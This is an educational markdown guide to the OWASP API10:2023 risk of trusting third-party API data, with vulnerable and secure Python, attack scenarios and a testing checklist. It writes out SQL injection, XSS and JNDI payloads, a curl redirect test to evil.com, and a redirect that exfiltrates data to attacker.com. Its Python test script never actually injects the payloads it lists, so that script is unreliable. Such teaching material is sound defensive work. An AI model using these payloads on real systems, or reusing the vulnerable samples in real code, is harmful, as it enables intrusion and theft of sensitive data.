# 🔗 API10:2023 – Unsafe Consumption of APIs

> **OWASP API Security Top 10 – 2023 Edition**
> **Risk Rating:** 🟠 High | **Prevalence:** Common | **Exploitability:** Medium

---

## 📑 Table of Contents

1. [What is Unsafe Consumption of APIs?](#what-is-unsafe-consumption-of-apis)
2. [Why is it #10?](#why-is-it-10)
3. [How Does It Work?](#how-does-it-work)
4. [Attack Flow Diagram](#attack-flow-diagram)
5. [Vulnerable vs Secure Code](#vulnerable-vs-secure-code)
6. [Real-World Attack Scenarios](#real-world-attack-scenarios)
7. [VAPT Testing Guide](#vapt-testing-guide)
8. [Tools & Techniques](#tools--techniques)
9. [Prevention & Mitigation](#prevention--mitigation)
10. [Interview Q&A](#interview-qa)
11. [Quick Reference Card](#quick-reference-card)
12. [References](#references)

---

## What is Unsafe Consumption of APIs?

**Unsafe Consumption of APIs** occurs when your API **trusts data from third-party APIs** more than it should, applying **weaker security standards** (less validation, no sanitization) to data received from external services compared to direct user input.

### 💡 In Simple Terms

You wouldn't eat food from a stranger without checking it, right? But imagine you receive food from a well-known restaurant (trusted brand). You might eat it without checking – even though the kitchen could have been compromised.

Similarly, developers trust data from "reputable" APIs (Google Maps, Stripe, partner services) and skip validation. If that trusted API gets compromised, your application becomes vulnerable too.

### 🧩 Key Concepts

| Term                    | Meaning                                                                       |
| ----------------------- | ----------------------------------------------------------------------------- |
| **Third-Party API**     | An external API your application integrates with (payment, maps, email, etc.) |
| **Supply Chain Attack** | Attacking a system through its trusted suppliers/integrations                 |
| **Input Validation**    | Checking data for correctness, safety, and expected format                    |
| **Sanitization**        | Cleaning data to remove potentially harmful content                           |
| **Trust Boundary**      | The line between trusted and untrusted data sources                           |
| **Transitive Trust**    | Trusting data because you trust the source, even if the data itself is unsafe |

### ⚠️ The Trust Problem

```
┌──────────────────────────────────────────────────────────┐
│              The Trust Hierarchy Problem                   │
├──────────────────────────────────────────────────────────┤
│                                                           │
│  USER INPUT → "Everyone knows you must validate this"    │
│  ┌───────┐                                               │
│  │ ✅✅✅ │  Maximum validation, sanitization, escaping   │
│  └───────┘                                               │
│                                                           │
│  THIRD-PARTY API → "It's from Google, it must be safe!" │
│  ┌───────┐                                               │
│  │ ❌❌❌ │  No validation, raw data used directly        │
│  └───────┘                                               │
│                                                           │
│  INTERNAL SERVICE → "It's from our own microservice"     │
│  ┌───────┐                                               │
│  │ ❌❌❌ │  No validation at all, fully trusted          │
│  └───────┘                                               │
│                                                           │
│  🚨 ALL DATA SHOULD BE TREATED AS POTENTIALLY HOSTILE   │
│                                                           │
└──────────────────────────────────────────────────────────┘
```

---

## Why is it #10?

1. **Growing API ecosystems** – Modern apps integrate with dozens of third-party APIs.
2. **Implicit trust** – Developers assume "big company APIs" are always safe.
3. **Supply chain attacks** – Compromising a third-party API affects all consumers.
4. **Blind redirects** – Following redirects from third-party APIs without checking.
5. **Data injection** – Third-party data stored in your database can contain payloads.

---

## How Does It Work?

### 🎯 Attack Vectors

#### 1. **SQL Injection via Third-Party Data**

Your API receives data from a third-party service and stores it in your database without sanitization:

```
Third-Party Address API → Returns: "123 Main St'; DROP TABLE users;--"
Your API → Stores it directly in SQL query → 💥 SQL Injection!
```

#### 2. **Blind Redirect Following**

Your API integrates with a third-party that gets compromised. It starts returning redirect responses:

```http
# Your API sends data to partner
POST /partner/store_data
{"data": "sensitive_info"}

# Partner now returns a redirect (compromised!)
HTTP/1.1 308 Permanent Redirect
Location: https://attacker.com/

# Your API follows the redirect without checking
# → Sends sensitive_info to attacker.com! 🚨
```

#### 3. **Malicious Repository Names**

When integrating with services that return names/identifiers, those values may contain injection payloads:

```
Repository name: '; DROP TABLE repos;--
Your API builds SQL: SELECT * FROM repos WHERE name = ''; DROP TABLE repos;--'
→ SQL Injection! 💥
```

#### 4. **Unencrypted Communication**

```
Your API ──── HTTP (plaintext) ────→ Third-Party API
             ↑
      Man-in-the-middle can
      read/modify all data! 🚨
```

#### 5. **No Resource Limits on Third-Party Responses**

```
Your API fetches data from partner API
Partner API returns 500MB of data (compromised)
Your API tries to process 500MB → Memory exhaustion → DoS!
```

---

## Attack Flow Diagram

### SQL Injection via Third-Party Service

```
┌──────────────┐     ┌──────────────┐     ┌──────────────────┐
│  Bad Actor    │     │  Third-Party  │     │  Your API        │
│              │     │  Address API  │     │  (Vulnerable)    │
└──────┬───────┘     └──────┬───────┘     └──────┬───────────┘
       │                     │                     │
       │  1. Creates         │                     │
       │  malicious          │                     │
       │  business with      │                     │
       │  SQLi in address    │                     │
       │────────────────────►│                     │
       │                     │                     │
       │  Address stored:    │                     │
       │  "123'; DROP        │                     │
       │   TABLE users;--"   │                     │
       │                     │                     │
       │                     │                     │
       │  2. Attacker        │                     │
       │  triggers your      │                     │
       │  API to fetch       │                     │
       │  the address        │                     │
       │─────────────────────────────────────────►│
       │                     │                     │
       │                     │  3. Your API        │
       │                     │  fetches address    │
       │                     │◄────────────────────│
       │                     │                     │
       │                     │  4. Returns         │
       │                     │  malicious address  │
       │                     │────────────────────►│
       │                     │                     │
       │                     │  5. Your API stores │
       │                     │  it in SQL without  │
       │                     │  sanitization       │
       │                     │                     │
       │                     │  INSERT INTO        │
       │                     │  addresses ...      │
       │                     │  '123'; DROP TABLE  │
       │                     │  users;--'          │
       │                     │                     │
       │                     │  🚨 SQL INJECTION!  │
       │                     │  Tables dropped!    │
```

### Redirect Attack (308 Permanent Redirect)

```
┌──────────────────────────────────────────────────────────────┐
│                   308 Redirect Attack                         │
├──────────────────────────────────────────────────────────────┤
│                                                               │
│  NORMAL FLOW:                                                │
│  Your API ─── POST /store_phr_record ──→ Partner API         │
│           ←── 200 OK ──────────────────                      │
│                                                               │
│  AFTER PARTNER COMPROMISE:                                   │
│  Your API ─── POST /store_phr_record ──→ Partner API         │
│           ←── 308 Redirect ────────────                      │
│               Location: https://attacker.com/                │
│                                                               │
│  Your API ─── POST /store_phr_record ──→ attacker.com       │
│              (SAME request body with sensitive data!)         │
│           ←── 200 OK ──────────────────                      │
│                                                               │
│  Result: Sensitive medical data sent to attacker 🚨         │
│                                                               │
│  Data sent to attacker:                                      │
│  { "genome": "ACTAGTAG__TTGADDAAIICCTT..." }                │
│                                                               │
└──────────────────────────────────────────────────────────────┘
```

---

## Vulnerable vs Secure Code

### ❌ Vulnerable: No Validation on Third-Party Data

```python
import requests

# ❌ VULNERABLE – Trusting third-party data completely
@app.route('/api/enrich_address', methods=['POST'])
@jwt_required()
def enrich_address():
    user_address = request.json.get('address')

    # Fetch enriched data from third-party service
    response = requests.get(
        f"https://address-api.partner.com/enrich",
        params={"address": user_address}
    )
    enriched = response.json()

    # ⚠️ Directly using third-party data in SQL query without sanitization!
    db.engine.execute(
        f"INSERT INTO addresses (user_id, street, city, zip) "
        f"VALUES ({user_id}, '{enriched['street']}', '{enriched['city']}', '{enriched['zip']}')"
    )
    # If enriched['street'] = "123'; DROP TABLE users;--"  → SQL Injection!

    return jsonify({"message": "Address updated"}), 200
```

### ✅ Secure: Validate All Third-Party Data

```python
import requests
from sqlalchemy import text
import re

# ✅ SECURE – Treat third-party data like user input
@app.route('/api/enrich_address', methods=['POST'])
@jwt_required()
def enrich_address():
    user_address = request.json.get('address')

    # ✅ Use HTTPS
    response = requests.get(
        "https://address-api.partner.com/enrich",
        params={"address": user_address},
        timeout=5,                      # ✅ Timeout
        allow_redirects=False,          # ✅ Don't follow redirects
    )

    # ✅ Check response status
    if response.status_code != 200:
        return jsonify({"error": "Address service unavailable"}), 503

    # ✅ Limit response size
    if len(response.content) > 10000:
        return jsonify({"error": "Invalid response from address service"}), 502

    enriched = response.json()

    # ✅ Validate and sanitize EVERY field
    street = sanitize_string(enriched.get('street', ''))
    city = sanitize_string(enriched.get('city', ''))
    zip_code = sanitize_zip(enriched.get('zip', ''))

    if not all([street, city, zip_code]):
        return jsonify({"error": "Invalid address data"}), 400

    # ✅ Use parameterized queries (never string interpolation!)
    db.session.execute(
        text("INSERT INTO addresses (user_id, street, city, zip) VALUES (:uid, :street, :city, :zip)"),
        {"uid": user_id, "street": street, "city": city, "zip": zip_code}
    )
    db.session.commit()

    return jsonify({"message": "Address updated"}), 200


def sanitize_string(value, max_length=200):
    """Sanitize a string from third-party data."""
    if not isinstance(value, str):
        return None
    # Remove potentially dangerous characters
    value = re.sub(r'[;\'"\\<>{}]', '', value)
    return value[:max_length].strip()

def sanitize_zip(value):
    """Validate zip code format."""
    if not isinstance(value, str):
        return None
    if not re.match(r'^\d{5}(-\d{4})?$', value):
        return None
    return value
```

### ❌ Vulnerable: Following Redirects Blindly

```python
# ❌ VULNERABLE – Follows redirects, sending data to unknown destinations
def send_to_partner(data):
    response = requests.post(
        "https://partner-api.com/store",
        json=data,
        allow_redirects=True  # ⚠️ Will follow 308 to attacker.com!
    )
    return response
```

### ✅ Secure: Redirect Protection

```python
# ✅ SECURE – Don't follow redirects, validate destinations
ALLOWED_REDIRECT_DOMAINS = ['partner-api.com', 'partner-cdn.com']

def send_to_partner(data):
    response = requests.post(
        "https://partner-api.com/store",
        json=data,
        allow_redirects=False  # ✅ Don't auto-follow
    )

    # ✅ Handle redirects manually with validation
    if response.status_code in [301, 302, 307, 308]:
        redirect_url = response.headers.get('Location')
        parsed = urlparse(redirect_url)

        if parsed.hostname not in ALLOWED_REDIRECT_DOMAINS:
            raise SecurityError(f"Unexpected redirect to {parsed.hostname}")

        if parsed.scheme != 'https':
            raise SecurityError("Redirect to non-HTTPS URL")

        # Only follow if redirect is to a known, safe domain
        response = requests.post(redirect_url, json=data, allow_redirects=False)

    return response
```

### ❌ Vulnerable: Unencrypted API Communication

```python
# ❌ VULNERABLE – HTTP instead of HTTPS
def get_user_data_from_partner(user_id):
    response = requests.get(
        f"http://partner-api.com/users/{user_id}"  # ⚠️ HTTP!
    )
    return response.json()
```

### ✅ Secure: Encrypted + Validated Communication

```python
# ✅ SECURE – HTTPS + certificate validation + timeout
def get_user_data_from_partner(user_id):
    response = requests.get(
        f"https://partner-api.com/users/{user_id}",  # ✅ HTTPS
        verify=True,             # ✅ Verify SSL certificate
        timeout=10,              # ✅ Timeout
        cert=('/path/client.cert', '/path/client.key')  # ✅ mTLS
    )

    # ✅ Validate response before using
    if response.status_code != 200:
        raise IntegrationError("Partner API returned error")

    data = response.json()

    # ✅ Validate response schema
    if not validate_schema(data, expected_user_schema):
        raise IntegrationError("Unexpected response format")

    return data
```

---

## Real-World Attack Scenarios

### 📌 Scenario 1: SQLi via Third-Party Address Service

**Setup:** Your API enriches user addresses using a third-party geocoding service.

**Attack:** Attacker creates a business on the third-party platform with a malicious address:

```
Business Name: "Coffee Shop"
Address: "123 Main St'; DROP TABLE users;--"
```

When your API fetches this business's address and stores it without sanitization → **SQL Injection** → database wiped.

---

### 📌 Scenario 2: Medical Data Theft via Redirect

**Setup:** Your API stores sensitive medical records through a third-party storage provider.

```http
POST /user/store_phr_record
{"genome": "ACTAGTAG__TTGADDAAIICCTT..."}
```

**Attack:** Third-party gets compromised, starts returning 308 redirects:

```http
HTTP/1.1 308 Permanent Redirect
Location: https://attacker.com/
```

Your API follows the redirect and sends the **exact same request** (with genome data) to `attacker.com`.

---

### 📌 Scenario 3: SQL Injection via Repository Name

**Setup:** Your CI/CD system integrates with a Git provider and stores repo names.

**Attack:** Attacker creates a repository named: `'; drop db;--`

When your system processes this repo:

```sql
SELECT * FROM repos WHERE name = ''; drop db;--'
```

→ **Database dropped!**

---

## VAPT Testing Guide

### 🔍 Step-by-Step Testing

#### Step 1: Map Third-Party Integrations

```
Identify all external APIs your application consumes:
□ Payment processors (Stripe, PayPal, Razorpay)
□ Maps/geocoding (Google Maps, Mapbox)
□ Email services (SendGrid, SES)
□ Storage (S3, Google Cloud Storage)
□ Authentication (Auth0, Firebase)
□ Analytics (Google Analytics, Mixpanel)
□ CRM/ERP systems
□ Partner/vendor APIs
```

#### Step 2: Test Input Validation on Third-Party Data

```
For each integration:
1. Can you control what the third-party returns?
   (e.g., create a malicious listing on the platform)
2. Is the response validated/sanitized before storage?
3. Is the response validated before display?
4. Are SQL/XSS/injection payloads in third-party data blocked?
```

#### Step 3: Test Redirect Handling

```bash
# Check if the API follows redirects
curl -v -X POST "https://api.target.com/partner_integration" \
    -d '{"callback": "https://httpbin.org/redirect-to?url=https://evil.com"}'

# Does the API follow the redirect to evil.com?
```

#### Step 4: Test Communication Security

```bash
# Check if third-party calls use HTTPS
# Monitor network traffic with tcpdump or Wireshark
# Look for HTTP (non-TLS) connections to external services
```

### 📋 Testing Checklist

| #   | Test Case                                          | Status |
| --- | -------------------------------------------------- | ------ |
| 1   | All third-party communication over HTTPS?          | ☐      |
| 2   | Data from third-parties validated before use?      | ☐      |
| 3   | Data from third-parties sanitized before storage?  | ☐      |
| 4   | Redirects from third-parties not followed blindly? | ☐      |
| 5   | Response size limits on third-party calls?         | ☐      |
| 6   | Timeouts set for third-party calls?                | ☐      |
| 7   | TLS certificates validated?                        | ☐      |
| 8   | Third-party API security posture assessed?         | ☐      |
| 9   | Parameterized queries used for third-party data?   | ☐      |
| 10  | Redirect destinations allow-listed?                | ☐      |

---

## Tools & Techniques

### 🛠️ Testing Third-Party Data Flow

```python
# Intercepting and testing third-party data handling
import requests
from unittest.mock import patch

def test_sqli_via_partner():
    """Test if SQL injection is possible via third-party data."""

    # Mock the third-party API response with malicious data
    malicious_responses = [
        {"street": "123'; DROP TABLE users;--", "city": "Test", "zip": "12345"},
        {"street": "<script>alert('xss')</script>", "city": "Test", "zip": "12345"},
        {"street": "' OR '1'='1", "city": "Test", "zip": "12345"},
        {"street": "${jndi:ldap://evil.com/a}", "city": "Test", "zip": "12345"},
    ]

    for payload in malicious_responses:
        # Test if the application properly handles malicious third-party data
        response = requests.post(
            "https://api.target.com/api/enrich_address",
            json={"address": "test_address"},
            headers={"Authorization": f"Bearer {token}"}
        )

        # Check if the payload was stored or if it was sanitized
        check = requests.get(
            "https://api.target.com/api/my_addresses",
            headers={"Authorization": f"Bearer {token}"}
        )

        if "DROP TABLE" in check.text or "<script>" in check.text:
            print(f"🚨 VULNERABLE: Payload stored: {payload}")
        else:
            print(f"✅ SAFE: Payload sanitized")
```

### 🛠️ Burp Suite – Intercept Third-Party Calls

1. Configure Burp as upstream proxy.
2. Monitor all outbound API calls.
3. Check which ones use HTTP vs HTTPS.
4. Modify third-party responses to inject payloads.

---

## Prevention & Mitigation

### ✅ Best Practices

| #   | Strategy                        | Details                                              |
| --- | ------------------------------- | ---------------------------------------------------- |
| 1   | **Validate ALL input**          | Treat third-party data like user input               |
| 2   | **Always use HTTPS**            | Encrypted communication for all API interactions     |
| 3   | **Don't follow redirects**      | Or validate redirect destinations against allow list |
| 4   | **Parameterized queries**       | Never build SQL from third-party strings             |
| 5   | **Response limits**             | Set size limits and timeouts for third-party calls   |
| 6   | **Assess third-party security** | Evaluate partners' API security posture              |
| 7   | **Schema validation**           | Validate response structure before processing        |
| 8   | **mTLS**                        | Mutual TLS for high-security integrations            |

### 🏗️ Secure Third-Party Integration Pattern

```python
class SecureAPIClient:
    """Base class for secure third-party API integration."""

    def __init__(self, base_url, api_key, allowed_redirects=None):
        self.base_url = base_url
        self.api_key = api_key
        self.allowed_redirects = allowed_redirects or []
        self.session = requests.Session()

        # ✅ Security defaults
        self.session.verify = True              # SSL verification
        self.session.headers.update({
            'Authorization': f'Bearer {api_key}',
            'Accept': 'application/json'
        })

    def _request(self, method, path, **kwargs):
        url = f"{self.base_url}{path}"

        # ✅ Force HTTPS
        if not url.startswith('https://'):
            raise SecurityError("HTTPS required for all API calls")

        # ✅ Set defaults
        kwargs.setdefault('timeout', 10)
        kwargs.setdefault('allow_redirects', False)

        response = self.session.request(method, url, **kwargs)

        # ✅ Handle redirects safely
        if response.is_redirect:
            self._handle_redirect(response)

        # ✅ Validate response
        self._validate_response(response)

        return response

    def _handle_redirect(self, response):
        location = response.headers.get('Location', '')
        parsed = urlparse(location)
        if parsed.hostname not in self.allowed_redirects:
            raise SecurityError(f"Blocked redirect to {parsed.hostname}")

    def _validate_response(self, response):
        # ✅ Check content length
        content_length = int(response.headers.get('Content-Length', 0))
        if content_length > 10_000_000:  # 10MB limit
            raise SecurityError("Response too large")

        # ✅ Check content type
        content_type = response.headers.get('Content-Type', '')
        if 'application/json' not in content_type:
            raise SecurityError(f"Unexpected content type: {content_type}")

# Usage
partner_api = SecureAPIClient(
    base_url="https://partner-api.com",
    api_key=os.environ['PARTNER_API_KEY'],
    allowed_redirects=['partner-api.com', 'partner-cdn.com']
)

data = partner_api._request('GET', '/users/123').json()
# ✅ Still validate the data before using it!
validated_data = validate_and_sanitize(data, user_schema)
```

---

## Interview Q&A

### ❓ Q1: Why do developers trust third-party API data more than user input?

**A:** Cognitive bias – "If it comes from Google/Stripe/a big company, it must be safe." Developers validate user input because they know it's untrusted, but they treat partner API responses as pre-validated data. However, third-party APIs can be compromised, return unexpected data, or have their own vulnerabilities. **All external data should be treated as untrusted**, regardless of source.

---

### ❓ Q2: What is a supply chain attack in the context of APIs?

**A:** A supply chain attack targets the third-party APIs your application depends on. Instead of attacking your API directly, the attacker compromises a partner API. When your application consumes the compromised data, the malicious payload (SQL injection, XSS, malware) executes in your context. It's like poisoning a supplier to affect all downstream consumers.

---

### ❓ Q3: How can a 308 redirect be used in an API attack?

**A:** If a third-party API gets compromised and returns a `308 Permanent Redirect` to an attacker's URL, an API client that follows redirects will re-send the **exact same request** (including sensitive body data) to the attacker's server. With `POST` requests, this means sensitive data like medical records, payment info, or credentials can be redirected to the attacker. Prevention: Set `allow_redirects=False` and validate redirect locations.

---

### ❓ Q4: How do you assess a third-party API's security before integrating?

**A:**

1. **Documentation review** – Check their security practices, compliance (SOC2, ISO27001).
2. **TLS check** – Verify they use HTTPS with strong ciphers.
3. **Authentication** – Check if they use OAuth/API keys/mTLS.
4. **Error handling** – See if they expose sensitive info in errors.
5. **Rate limiting** – Verify they have abuse prevention.
6. **Security history** – Check for past breaches or vulnerabilities.
7. **Data handling** – Understand what data they store and for how long.
8. **Contract review** – Check SLAs, data processing agreements, incident response.

---

### ❓ Q5: What's the difference between API9 and API10?

**A:**

- **API9 (Improper Inventory)** = **Your own** APIs are not properly tracked/managed.
- **API10 (Unsafe Consumption)** = **Other people's** APIs are consumed without proper security.

API9 is about knowing what you expose; API10 is about securing what you consume.

---

## Quick Reference Card

```
╔══════════════════════════════════════════════════════════╗
║      API10:2023 – Unsafe Consumption of APIs             ║
╠══════════════════════════════════════════════════════════╣
║                                                          ║
║  WHAT:  Trusting third-party API data without validation ║
║  WHERE: All external API integrations                    ║
║  HOW:   SQLi via partner data, redirect hijacking        ║
║  RISK:  SQL injection, data theft, supply chain attack   ║
║                                                          ║
║  RULE:  Treat ALL external data as untrusted!            ║
║                                                          ║
║  FIX:   ✅ Validate and sanitize third-party data        ║
║         ✅ Always use HTTPS (never HTTP)                  ║
║         ✅ Don't follow redirects blindly                 ║
║         ✅ Set timeouts and response size limits          ║
║         ✅ Use parameterized queries for all data         ║
║         ✅ Assess third-party API security posture        ║
║                                                          ║
║  CWE:   CWE-20, CWE-295, CWE-319                       ║
╚══════════════════════════════════════════════════════════╝
```

---

## References

| Resource                                 | Link                                                                             |
| ---------------------------------------- | -------------------------------------------------------------------------------- |
| OWASP API10:2023                         | https://owasp.org/API-Security/editions/2023/en/0xaa-unsafe-consumption-of-apis/ |
| CWE-20: Improper Input Validation        | https://cwe.mitre.org/data/definitions/20.html                                   |
| CWE-295: Improper Certificate Validation | https://cwe.mitre.org/data/definitions/295.html                                  |
| CWE-319: Cleartext Transmission          | https://cwe.mitre.org/data/definitions/319.html                                  |
| OWASP Input Validation Cheat Sheet       | https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html |

---

> 📝 **Author's Note:** This is the most underestimated vulnerability in the Top 10. Everyone validates user input, but almost nobody validates third-party API data. Remember the golden rule: **ALL external data is untrusted**, whether it comes from a user's browser or from Google's API. If you wouldn't put user input directly in a SQL query, don't do it with third-party data either!
